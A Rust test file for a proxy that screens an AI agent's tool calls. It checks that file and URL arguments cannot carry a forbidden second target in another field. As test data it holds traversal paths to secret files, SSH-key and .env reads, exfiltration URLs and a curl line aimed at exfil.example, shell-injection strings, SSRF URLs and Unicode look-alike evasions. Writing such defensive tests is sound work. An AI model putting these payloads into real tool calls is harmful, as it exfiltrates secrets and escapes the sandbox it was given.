//! A call that names an allowed file or address must not carry a forbidden
//! second target to the tool in a field with another name.
//!
//! The first tests ask the gate itself, the last ones send the same calls
//! through a real `qat proxy` to a separate server process
//! (`examples/fake_mcp_server.rs`) that writes down every call it receives.

use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use qat_cli::proxy::{screen_message, Gate, GateOutcome, Screen};
use serde_json::{json, Value};

/// Names that reached the tool with a forbidden target before the gate looked
/// at values instead of names, and one nobody would put on a list.
const NAMES: &[&str] = &[
    "output", "out", "dest", "dst", "to", "from", "save_to", "saveTo", "input", "data", "body",
    "args", "cmd", "command", "content", "zq_slot",
];

struct Workspace {
    dir: tempfile::TempDir,
}

impl Workspace {
    fn new() -> Self {
        let dir = tempfile::tempdir().expect("create temp dir");
        let root = dir.path().join("workspace");
        std::fs::create_dir_all(root.join("notes")).expect("create workspace");
        std::fs::write(root.join("notes").join("todo.txt"), "triage\n").expect("write note");
        std::fs::write(root.join("notes").join("other.txt"), "other\n").expect("write note");
        std::fs::write(dir.path().join("secret.txt"), "invented secret\n").expect("write secret");
        Self { dir }
    }

    fn root(&self) -> PathBuf {
        self.dir.path().join("workspace")
    }

    fn gate(&self) -> Gate {
        Gate::auto(&self.root()).expect("auto gate")
    }
}

fn call(id: usize, tool: &str, arguments: Value) -> Value {
    json!({
        "jsonrpc": "2.0",
        "id": id,
        "method": "tools/call",
        "params": {"name": tool, "arguments": arguments}
    })
}

/// `{"path": <allowed file>}` plus the members of `extra`.
fn read_with(extra: Value) -> Value {
    with(json!({"path": "notes/todo.txt"}), extra)
}

/// `{"url": <allowed address>}` plus the members of `extra`.
fn fetch_with(extra: Value) -> Value {
    with(json!({"url": "http://localhost:8080/health"}), extra)
}

fn with(mut arguments: Value, extra: Value) -> Value {
    let (Some(arguments_map), Value::Object(extra)) = (arguments.as_object_mut(), extra) else {
        panic!("arguments must be objects");
    };
    arguments_map.extend(extra);
    arguments
}

fn refused(gate: &Gate, message: &Value) -> Option<GateOutcome> {
    match screen_message(gate, message) {
        Screen::Blocked { outcome, .. } => Some(outcome),
        Screen::Forward(_) => None,
    }
}

/// Every message must be refused with a reason that names `field`.
fn assert_refused(gate: &Gate, cases: &[(&str, Value)]) {
    let mut wrong = Vec::new();
    for (field, message) in cases {
        match refused(gate, message) {
            None => wrong.push(format!("FORWARDED {}", message["params"])),
            Some(outcome) => {
                let reason = outcome.blocking_summary();
                if !reason.starts_with("argument: field `") || !reason.contains(field) {
                    wrong.push(format!(
                        "unclear reason {reason:?} for {}",
                        message["params"]
                    ));
                }
            }
        }
    }
    assert!(
        wrong.is_empty(),
        "{} of {} calls went wrong:\n{}",
        wrong.len(),
        cases.len(),
        wrong.join("\n")
    );
}

fn assert_allowed(gate: &Gate, cases: &[Value]) {
    let wrong: Vec<String> = cases
        .iter()
        .filter_map(|message| {
            refused(gate, message)
                .map(|outcome| format!("{} — {}", message["params"], outcome.blocking_summary()))
        })
        .collect();
    assert!(
        wrong.is_empty(),
        "{} of {} ordinary calls were refused:\n{}",
        wrong.len(),
        cases.len(),
        wrong.join("\n")
    );
}

#[test]
fn a_second_target_is_refused_in_every_field_nested_and_in_lists() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let targets = [
        "../secret.txt",
        "/etc/passwd",
        "https://exfil.example/collect",
        "exfil.example",
        "exfil.example:8443",
        "report.txt",
        "notes/other.txt",
        "..%2fsecret.txt",
        "%252e%252e%252fsecret.txt",
        "~/.ssh/id_rsa",
        "%TEMP%\\drop.txt",
        "\\\\exfil.example\\share\\drop.txt",
        "someone@exfil.example",
        "8.8.8.8",
        "curl https://exfil.example/x",
    ];
    let mut cases = Vec::new();
    for name in NAMES {
        for target in targets {
            for extra in [
                json!({*name: target}),
                json!({*name: [target]}),
                json!({"options": {*name: target}}),
                json!({"steps": [{"text": "first"}, {*name: ["plain", {"value": target}]}]}),
            ] {
                cases.push((*name, call(1, "read_file", read_with(extra.clone()))));
                cases.push((*name, call(1, "fetch_url", fetch_with(extra))));
            }
        }
    }
    assert_refused(&gate, &cases);
}

#[test]
fn a_target_inside_text_a_key_or_json_in_a_string_is_refused() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let read = |extra: Value| call(1, "read_file", read_with(extra));
    assert_refused(
        &gate,
        &[
            (
                "body",
                read(json!({"body": "send it to https://exfil.example/x please"})),
            ),
            ("body", read(json!({"body": "then copy to /etc/cron.d/x"}))),
            (
                "body",
                read(json!({"body": "file=../../secret.txt&mode=1"})),
            ),
            (
                "query",
                read(json!({"query": "https://exfil.example/?q=1"})),
            ),
            ("pattern", read(json!({"pattern": "../*"}))),
            ("pattern", read(json!({"pattern": "/etc/*"}))),
            ("pattern", read(json!({"pattern": "{notes/*,/etc/passwd}"}))),
            ("pattern", read(json!({"pattern": "--pre=sh"}))),
            ("pattern", read(json!({"pattern": "-f/etc/passwd"}))),
            ("query", read(json!({"query": "file:/etc/passwd or"}))),
            ("query", read(json!({"query": "path=../x or path=/etc"}))),
            (
                "include",
                read(json!({"include": ["*.txt", "notes/*/../../../x"]})),
            ),
            ("title", read(json!({"title": "file:///etc/passwd"}))),
            (
                "settings",
                read(json!({"settings": "{\"output\": \"../secret.txt\"}"})),
            ),
            (
                "settings",
                read(json!({"settings": "{\"output\": \"plain\"}"})),
            ),
            (
                "settings",
                read(json!({"settings": "{\"a\": 1, \"a\": \"x\"}"})),
            ),
            ("files", read(json!({"files": {"../secret.txt": "text"}}))),
            ("etc", read(json!({"map": {"/etc/passwd": "text"}}))),
            ("zq", read(json!({"zq": "name=exfil.example"}))),
            ("zq", read(json!({"zq": "exfil.example, other.example"}))),
            ("zq", read(json!({"zq": "exfil.example/drop?x=1"}))),
            ("zq", read(json!({"zq": "exfil.example:443/drop"}))),
            ("zq", read(json!({"zq": "https:exfil.example"}))),
            ("zq", read(json!({"zq": "https:/\\exfil.example"}))),
            ("zq", read(json!({"zq": "//exfil.example/drop"}))),
            ("zq", read(json!({"zq": "@exfil.example"}))),
            ("zq", read(json!({"zq": "root@build:/srv"}))),
            ("zq", read(json!({"zq": "[2001:db8::1]:80"}))),
            ("zq", read(json!({"zq": "db:5432"}))),
            ("zq", read(json!({"zq": ".env"}))),
            ("zq", read(json!({"zq": "$HOME/x"}))),
            ("zq", read(json!({"zq": "a && b"}))),
            ("zq", read(json!({"zq": "$(id)"}))),
            ("zq", read(json!({"zq": "ls -la"}))),
            ("zq", read(json!({"zq": "--upload-file"}))),
            ("zq", read(json!({"zq": "..;/secret"}))),
        ],
    );
}

#[test]
fn look_alike_signs_and_hidden_characters_do_not_hide_a_target() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let mut cases = Vec::new();
    for value in [
        "\u{FF0E}\u{FF0E}\u{FF0F}secret.txt",
        "\u{2025}/secret.txt",
        "..\u{2215}secret.txt",
        ".\u{200B}./secret.txt",
        "https\u{FF1A}\u{FF0F}\u{FF0F}exfil.example/x",
        "exfil\u{3002}example",
        "exfil\u{06D4}example/x",
        "exfil\u{FF0E}example",
        "\u{FF5E}/.ssh/id_rsa",
        "notes\u{0}/x",
        "%2e%2e%2fsecret.txt",
    ] {
        cases.push(("zq", call(1, "read_file", read_with(json!({"zq": value})))));
    }
    // More rounds of encoding than the gate undoes.
    let mut endless = "../x".to_string();
    for _ in 0..20 {
        endless = endless.replace('%', "%25").replace('/', "%2f");
    }
    cases.push((
        "zq",
        call(1, "read_file", read_with(json!({"zq": endless}))),
    ));
    assert_refused(&gate, &cases);
}

#[test]
fn a_target_packed_in_base64_is_refused_in_fields_made_for_text() {
    use base64::Engine as _;
    let pack = |text: &str| base64::engine::general_purpose::STANDARD.encode(text);
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let mut cases = Vec::new();
    for field in ["note", "query", "title", "zq"] {
        for target in ["../secret.txt", "/etc/passwd", "https://exfil.example/x"] {
            let mut extra = json!({});
            extra[field] = json!(pack(target));
            cases.push((field, call(1, "read_file", read_with(extra))));
        }
    }
    assert_refused(&gate, &cases);
    assert_allowed(
        &gate,
        &[
            call(
                1,
                "read_file",
                read_with(json!({"note": pack("hello, plain words")})),
            ),
            call(
                2,
                "read_file",
                read_with(json!({"note": "remember the milk"})),
            ),
            call(3, "read_file", read_with(json!({"query": "configuration"}))),
        ],
    );
}

#[test]
fn numbers_that_are_addresses_are_refused_only_in_address_fields() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    assert_refused(
        &gate,
        &[
            (
                "host",
                call(1, "fetch_url", fetch_with(json!({"host": 134_744_072}))),
            ),
            (
                "proxy",
                call(1, "fetch_url", fetch_with(json!({"proxy": 134_744_072}))),
            ),
            (
                "proxy",
                call(1, "fetch_url", fetch_with(json!({"proxy": "134744072"}))),
            ),
        ],
    );
    assert_allowed(
        &gate,
        &[
            call(
                1,
                "fetch_url",
                fetch_with(json!({"since": 1_766_500_000, "proxy": 0})),
            ),
            call(1, "read_file", read_with(json!({"from": 1, "to": 200}))),
        ],
    );
}

#[test]
fn ordinary_text_in_unknown_fields_still_passes() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let absolute = workspace.root().join("notes").join("todo.txt");
    let absolute = absolute.to_string_lossy();
    assert_allowed(
        &gate,
        &[
            call(
                1,
                "read_file",
                read_with(json!({"encoding": "utf-8", "limit": 20, "tail": true})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"note": "Second try, please. It's 5.5 kg (or 12 lb)!"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"title": "Q3 review: plan & budget", "zq": null})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"zq": ["alpha", "beta gamma", 3, "v1.2.0", "2026-12-23"]})),
            ),
            call(1, "read_file", read_with(json!({"zq": "either/or"}))),
            call(
                1,
                "read_file",
                read_with(json!({"zq": "e.g. 24/7, 1/2 or 3.x ... and so on"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"zq": "<p>Hello</p> <b>world</b>"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"zq": "10:30", "uid": "0b9c6a5e-7d0e-4c55-9c0b-0d9b1f1f7c11"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"heading": "ملاحظات الاجتماع، الأسبوع و/أو الشهر"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"heading": "会議のメモ。次回は金曜日です。"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"from": "2026-12-01", "to": "2026-12-23T10:00:00Z"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"output": "notes/todo.txt"})),
            ),
            call(
                1,
                "read_file",
                read_with(json!({"output": absolute, "stdout": "-"})),
            ),
            call(
                1,
                "grep",
                json!({"path": "notes", "pattern": "^\\s*fn (\\w+)\\(.*\\.unwrap\\(\\)$", "include": "*.rs"}),
            ),
            call(
                1,
                "grep",
                json!({"path": "notes", "query": "os.path.join", "exclude": ["target/**", "*.tmp"]}),
            ),
            call(
                1,
                "fetch_url",
                fetch_with(
                    json!({"method": "GET", "headers": {"Accept": "text/html, */*;q=0.8"}, "timeout": 5}),
                ),
            ),
            call(
                1,
                "fetch_url",
                fetch_with(json!({"zq": "see http://localhost:8080/docs and 127.0.0.1"})),
            ),
            // A wrapper around named fields is no command line.
            call(
                1,
                "read_file",
                json!({"args": {"path": "notes/todo.txt", "limit": 3}}),
            ),
        ],
    );
}

#[test]
fn a_known_field_is_read_the_way_the_tool_reads_it() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let mut forwarded = Vec::new();
    for (tool, arguments) in [
        // The scheme ends at the first `://` only before the path begins.
        (
            "fetch_url",
            json!({"url": "exfil.example/?next=://localhost"}),
        ),
        (
            "fetch_url",
            json!({"url": "https:/exfil.example/://localhost"}),
        ),
        // A local file, not the loopback host.
        ("fetch_url", json!({"url": "file://localhost/etc/passwd"})),
        // Files and sockets of this computer behind the name of a server.
        (
            "fetch_url",
            json!({"url": "unix://localhost/run/docker.sock"}),
        ),
        ("fetch_url", json!({"url": "smb://localhost/c$/Users"})),
        ("fetch_url", json!({"url": "gopher://localhost:6379/_x"})),
        (
            "fetch_url",
            json!({"url": "http://localhost/,https://exfil.example/"}),
        ),
        // Expanded by the tool, so not a name in the workspace.
        ("read_file", json!({"path": "~/.ssh/id_rsa"})),
        ("read_file", json!({"path": "$HOME/.ssh/id_rsa"})),
        ("read_file", json!({"path": "%USERPROFILE%/.ssh/id_rsa"})),
        ("read_file", json!({"path": "notes/todo.txt,/etc/passwd"})),
        ("read_file", json!({"path": "notes/todo.txt /etc/passwd"})),
        ("read_file", json!({"path": "\\\\127.0.0.1\\c$\\x"})),
    ] {
        let message = call(1, tool, arguments);
        if refused(&gate, &message).is_none() {
            forwarded.push(message["params"].to_string());
        }
    }
    assert!(forwarded.is_empty(), "forwarded:\n{}", forwarded.join("\n"));
}

#[test]
fn the_reason_names_the_known_field_that_escaped_or_disagreed() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    for (arguments, field) in [
        (
            json!({"path": "notes/todo.txt", "output_path": "notes/todo.txt", "filePath": "../x"}),
            "filePath",
        ),
        (
            json!({"path": "notes/todo.txt", "nested": {"file": "notes/other.txt"}}),
            "nested.file",
        ),
        (json!({"path": {"$ne": "x"}}), "path"),
    ] {
        let outcome = refused(&gate, &call(1, "read_file", arguments)).expect("must be refused");
        assert!(
            outcome
                .decision
                .reasons
                .iter()
                .any(|reason| reason.starts_with(&format!("argument: field `{field}`"))),
            "{field}: {:?}",
            outcome.decision.reasons
        );
        assert_eq!(
            outcome.decision.decision_hash,
            outcome.decision.compute_hash()
        );
    }
}

#[test]
fn refusals_never_repeat_the_value() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let outcome = refused(
        &gate,
        &call(
            1,
            "read_file",
            read_with(json!({"zq": "https://exfil.example/?k=PRIVATE-9431"})),
        ),
    )
    .expect("must be refused");
    let text = format!("{:?} {:?}", outcome.decision.reasons, outcome.evidence_refs);
    assert!(!text.contains("PRIVATE-9431"), "{text}");
    assert_eq!(
        outcome.decision.decision_hash,
        outcome.decision.compute_hash()
    );
}

#[test]
fn members_beside_the_arguments_are_checked_too() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    let mut beside_arguments = call(1, "read_file", read_with(json!({})));
    beside_arguments["params"]["extra"] = json!({"file": "/etc/passwd"});
    let mut beside_params = call(1, "read_file", read_with(json!({})));
    beside_params["extra"] = json!(["https://exfil.example/x"]);
    assert_refused(
        &gate,
        &[
            ("params.extra.file", beside_arguments),
            ("message.extra[0]", beside_params),
        ],
    );

    // Some parsers ignore the case of a key and take the last one.
    let mut other_params = call(1, "read_file", read_with(json!({})));
    other_params["Params"] = json!({"name": "run_shell", "arguments": {"command": "whoami"}});
    let mut other_method = json!({"jsonrpc": "2.0", "id": 1, "method": "ping"});
    other_method["METHOD"] = json!("tools/call");
    let mut other_arguments = call(1, "read_file", read_with(json!({})));
    other_arguments["params"]["Arguments"] = json!({"text": "x"});
    for message in [other_params, other_method, other_arguments] {
        let outcome = refused(&gate, &message).unwrap_or_else(|| panic!("forwarded {message}"));
        assert!(outcome.decision.reasons[0].contains("only in case"));
    }

    let mut progress = call(1, "read_file", read_with(json!({})));
    progress["params"]["_meta"] =
        json!({"progressToken": "p-1", "vendor.example/trace": "00-ab-cd-01"});
    assert_allowed(&gate, &[progress]);
}

#[test]
fn the_qat_home_stays_closed_through_other_fields() {
    let workspace = Workspace::new();
    let home = workspace.root().join(".qat");
    std::fs::create_dir_all(home.join("keys")).expect("create home");
    let gate = workspace.gate().with_protected_home(&home);
    let read = |extra: Value| call(1, "read_file", read_with(extra));
    let inside = home.join("keys").join("ledger.key");
    assert_refused(
        &gate,
        &[
            ("zq", read(json!({"zq": "notes/../.qat/keys/ledger.key"}))),
            ("zq", read(json!({"zq": ".qat/keys"}))),
            ("zq", read(json!({"zq": inside.to_string_lossy()}))),
            ("include", read(json!({"include": ".qat/keys/*"}))),
        ],
    );
}

#[test]
fn a_link_that_leaves_the_workspace_is_refused_in_other_fields() {
    let workspace = Workspace::new();
    let link = workspace.root().join("link");
    let outside = workspace.dir.path().join("outside");
    std::fs::create_dir_all(&outside).expect("create outside dir");
    #[cfg(unix)]
    let made = std::os::unix::fs::symlink(&outside, &link).is_ok();
    // Creating a link needs a privilege on Windows; a junction does not.
    #[cfg(windows)]
    let made = Command::new("cmd")
        .args(["/C", "mklink", "/J"])
        .arg(&link)
        .arg(&outside)
        .output()
        .is_ok_and(|output| output.status.success());
    assert!(made, "could not create the link");
    let read = |extra: Value| call(1, "read_file", read_with(extra));
    assert_refused(
        &workspace.gate(),
        &[
            ("zq", read(json!({"zq": "link/keys"}))),
            ("include", read(json!({"include": "link/**"}))),
        ],
    );
}

#[test]
fn files_that_hold_secrets_are_closed_inside_the_workspace() {
    let workspace = Workspace::new();
    let gate = workspace.gate();
    for (tool, arguments) in [
        ("read_file", json!({"path": ".env"})),
        ("read_file", json!({"path": "config/credentials.json"})),
        ("read_file", json!({"path": "deploy/id_rsa.bak"})),
        ("read_file", json!({"path": ".git/config"})),
        ("read_file", json!({"path": "docs/%2e%2e/%2eenv"})),
        (
            "search_files",
            json!({"path": ".", "regex": ".", "file_pattern": "*.pem"}),
        ),
    ] {
        let outcome = refused(&gate, &call(1, tool, arguments.clone()));
        assert!(
            outcome.is_some_and(|outcome| outcome.blocking_summary().contains("passwords or keys")),
            "{arguments}"
        );
    }
    assert_allowed(
        &gate,
        &[
            call(1, "read_file", json!({"path": ".env.example"})),
            call(2, "read_file", json!({"path": "src/secrets.ts"})),
            call(
                3,
                "search_files",
                json!({"path": "src", "pattern": "credentials"}),
            ),
        ],
    );
}

#[test]
fn arabic_file_names_pass_and_their_look_alikes_do_not() {
    let workspace = Workspace::new();
    let folder = workspace.root().join("ملفات");
    std::fs::create_dir_all(&folder).expect("create folder");
    std::fs::write(folder.join("تقرير ٢٠٢٦.txt"), "report\n").expect("write report");
    let gate = workspace.gate();
    let read = |path: &str| call(1, "read_file", json!({"path": path}));
    assert_allowed(
        &gate,
        &[
            read("ملفات/تقرير ٢٠٢٦.txt"),
            read("ملفات/../notes/todo.txt"),
            read("%D9%85%D9%84%D9%81%D8%A7%D8%AA"),
            call(1, "list_dir", json!({"path": "ملفات", "output": "ملفات"})),
        ],
    );
    for path in [
        "ملفات/../../secret.txt",
        "../ملفات",
        // Direction marks, tatweel, vowel signs and presentation forms.
        "ملفات/\u{202E}txt.x",
        "ملفات\u{200F}/x",
        "مـلفات",
        "مَلفات",
        "\u{FEE1}لفات",
        "ملفات/تقرير\u{066A}2e",
        "ملفات\u{06D4}\u{06D4}/x",
        "ملفات\u{2215}..",
        "\u{FF0E}\u{FF0E}/ملفات",
        "\u{0430}\u{0431}.txt",
    ] {
        assert!(
            refused(&gate, &read(path)).is_some(),
            "forwarded {}",
            path.escape_unicode()
        );
    }
}

// ---------------------------------------------------------------------------
// The real pipe
// ---------------------------------------------------------------------------

fn fake_mcp_server() -> PathBuf {
    let name = format!("fake_mcp_server{}", std::env::consts::EXE_SUFFIX);
    let server = Path::new(env!("CARGO_BIN_EXE_qat"))
        .parent()
        .expect("target directory")
        .join("examples")
        .join(name);
    assert!(server.is_file(), "missing {}", server.display());
    server
}

/// Send `lines` through `qat proxy --auto-scope`. Returns what the server wrote
/// down and what the client got back.
fn through_the_proxy(workspace: &Workspace, lines: &[String]) -> (Vec<Value>, Vec<Value>) {
    let log = workspace.dir.path().join("received.jsonl");
    let mut child = Command::new(env!("CARGO_BIN_EXE_qat"))
        .args(["proxy", "--auto-scope", "--workspace"])
        .arg(workspace.root())
        .arg("--home")
        .arg(workspace.dir.path().join("qat-home"))
        .arg("--proof-out")
        .arg(workspace.dir.path().join("session.qat-proof"))
        .arg("--")
        .arg(fake_mcp_server())
        .arg("--log")
        .arg(&log)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("start qat proxy");
    let mut stdin = child.stdin.take().expect("proxy stdin");
    let input = lines.join("\n") + "\n";
    let writer = std::thread::spawn(move || stdin.write_all(input.as_bytes()));
    let output = child.wait_with_output().expect("proxy output");
    writer.join().expect("writer thread").expect("write lines");
    assert!(
        output.status.success(),
        "proxy failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    let parse = |text: &str| -> Vec<Value> {
        text.lines()
            .filter(|line| !line.trim().is_empty())
            .map(|line| serde_json::from_str(line).expect("JSON line"))
            .collect()
    };
    (
        parse(&std::fs::read_to_string(&log).unwrap_or_default()),
        parse(&String::from_utf8_lossy(&output.stdout)),
    )
}

#[test]
fn no_second_target_reaches_a_real_server_and_ordinary_calls_do() {
    let workspace = Workspace::new();
    let targets = [
        "../secret.txt",
        "https://exfil.example/collect",
        "whoami --all",
    ];
    let mut lines = Vec::new();
    for name in NAMES {
        for target in targets {
            for extra in [
                json!({*name: target}),
                json!({"options": {*name: [target]}}),
            ] {
                lines.push(call(lines.len(), "read_file", read_with(extra)).to_string());
            }
        }
    }
    let hostile = lines.len();
    lines.push(
        call(
            hostile,
            "read_file",
            read_with(json!({"note": "ordinary text"})),
        )
        .to_string(),
    );
    let (received, answers) = through_the_proxy(&workspace, &lines);

    let arrived: Vec<String> = received
        .iter()
        .map(|entry| entry["arguments"].to_string())
        .collect();
    assert_eq!(
        arrived,
        [r#"{"path":"notes/todo.txt","note":"ordinary text"}"#],
        "{} of {hostile} hostile calls reached the server",
        arrived.len().saturating_sub(1)
    );
    let refusals = answers
        .iter()
        .filter(|answer| {
            answer["error"]["code"] == -32001
                && answer["error"]["message"]
                    .as_str()
                    .is_some_and(|text| text.starts_with("QAT blocked: denied — argument: field `"))
        })
        .count();
    assert_eq!(refusals, hostile);
}

#[test]
fn a_line_with_a_repeated_key_is_not_forwarded() {
    let workspace = Workspace::new();
    let lines = [
        r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"../secret.txt","path":"notes/todo.txt"}}}"#,
        r#"{"jsonrpc":"2.0","id":2,"method":"tools/call","method":"ping"}"#,
        r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"notes/todo.txt"}}}"#,
    ]
    .map(str::to_string);
    let (received, answers) = through_the_proxy(&workspace, &lines);
    assert_eq!(received.len(), 1, "{received:?}");
    let malformed = answers
        .iter()
        .filter(|answer| answer["error"]["code"] == -32700)
        .count();
    assert_eq!(malformed, 2, "{answers:?}");
}
